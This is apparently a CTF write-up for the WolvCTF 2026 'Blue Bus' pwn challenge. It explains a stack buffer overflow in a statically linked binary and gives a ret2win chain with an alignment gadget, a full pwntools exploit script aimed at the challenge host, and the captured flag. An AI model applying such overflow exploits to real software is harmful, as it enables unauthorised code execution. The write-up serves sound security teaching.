---
title: Blue Bus - Stack Overflow to Argument-Free ret2win
tags:
  - ctf
  - pwn
  - stack-overflow
  - ret2win
  - static-binary
  - wolvctf
status: complete
updated: 2026-11-22
---

# 04 - Blue Bus

**Service:** `nc bus-tracker.wolvctf-2026.kctf.cloud 1337`
**Files:** `dis.tar (6).gz` → `chal`
**Flag:** `wctf{bus_ni9davhafgyy8iqq}`

> [!abstract] One-line summary
> Another 64-byte stack buffer with a 256-byte read. This time the win function needs no argument, so the chain is just padding + `ret` (for alignment) + the function address.

## 1. Recon

```bash
$ file chal
ELF 64-bit LSB executable, statically linked, not stripped

$ checksec --file=chal
RELRO           STACK CANARY      NX            PIE
Partial RELRO   Canary found      NX disabled   No PIE
```

Interesting details:

- **Statically linked** - libc is compiled in, so there are no PLT stubs for `printf`; you see `_IO_printf`, `__libc_read`, etc.
- **NX disabled** - the stack is executable. Shellcode would work, but a ret2win is simpler.
- **Canary found** in the binary, but the vulnerable function does not use one (read its disassembly - no `fs:0x28` load).

## 2. Finding the functions

The binary is stripped of libc symbol noise? No - it has 2106 symbols. Filter for the interesting ones:

```bash
nm -C chal | grep -iE 'dispatcherOverride|checkStopName| main'
```

```text
4017e5  dispatcherOverride
401871  checkStopName
4018b4  main
```

## 3. `dispatcherOverride` - the target

```asm
4017e5 <dispatcherOverride>:
  fopen("flag.txt", "r")
  if (!f) { puts("flag.txt missing"); exit(1); }
  fgets(buf, 0x100, f)
  printf("%s\n", buf)
  exit(0)
```

Key observations:

- **No arguments.** No `pop rdi` needed.
- It opens `flag.txt` relative to the working directory, so locally we must create `flag.txt` in the same folder.
- It calls `exit(0)`, so no continuation chain is required.

## 4. `checkStopName` - the bug

```asm
401871 <checkStopName>:
  push rbp
  mov  rbp, rsp
  sub  rsp, 0x40
  puts("=== Bus Tracker 3000 ===")
  puts("Enter your stop name: ")
  lea  rax, [rbp-0x40]
  mov  edx, 0x100
  mov  rsi, rax
  mov  edi, 0
  call __libc_read
  nop
  leave
  ret
```

Same shape as Blue Market:

- buffer at `rbp-0x40`
- `read(0, buf, 0x100)`
- **offset to RIP = 0x40 + 8 = 0x48**

## 5. Building the chain

Because there is no argument setup, the chain is minimal:

```text
'A' * 0x40        buffer
'B' * 8           saved rbp
0x4018b3          ret        <- alignment
0x4017e5          dispatcherOverride
```

Why the extra `ret`? Same reason as before: returning directly into a function leaves `rsp % 16 == 0`, but glibc expects `8` at function entry. Here `fopen` and `printf` need it. The `ret` at `0x4018b3` is the last instruction of `checkStopName` itself - a perfectly usable gadget.

## 6. Full PoC

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'warn'

HOST = 'bus-tracker.wolvctf-2026.kctf.cloud'
PORT = 1337

RET = 0x4018b3
DISPATCHER_OVERRIDE = 0x4017e5

def build():
    p  = b'A' * 0x40
    p += b'B' * 8
    p += p64(RET)
    p += p64(DISPATCHER_OVERRIDE)
    return p

# local test:
#   echo 'KCTF{test}' > flag.txt
#   io = process('/home/kali/bus_chal', cwd='/home/kali')
io = remote(HOST, PORT)
io.recvuntil(b'Enter your stop name: ')
io.send(build())
print(io.recvall(timeout=5).decode().strip())
```

## 7. Output

```text
wctf{bus_ni9davhafgyy8iqq}
```

> [!note] No "Override accepted" text here
> This binary's win function prints the flag directly with `"%s\n"`, so the output is just the flag.

## 8. Lessons

- Always check whether the win function takes arguments. If it does not, skip the `pop rdi` gadget entirely.
- A statically linked binary may have **NX disabled**, which opens the shellcode route - but a simple ret2win is still less error-prone.
- A `ret` instruction at the end of the vulnerable function is a convenient alignment gadget; no gadget search needed.

## Comparison with Blue Market

| | Blue Market | Blue Bus |
|---|---|---|
| Binary | Dynamic | Static |
| Canary | None | Present in binary, not in vulnerable function |
| NX | Enabled | Disabled |
| Win function args | `rdi == 0xc0ffee` | none |
| Chain length | 5 qwords | 2 qwords |
| Alignment fix needed | Yes | Yes |

## Next

[[05 - Comment Card]] - leaving the stack behind and exploiting a format string instead.
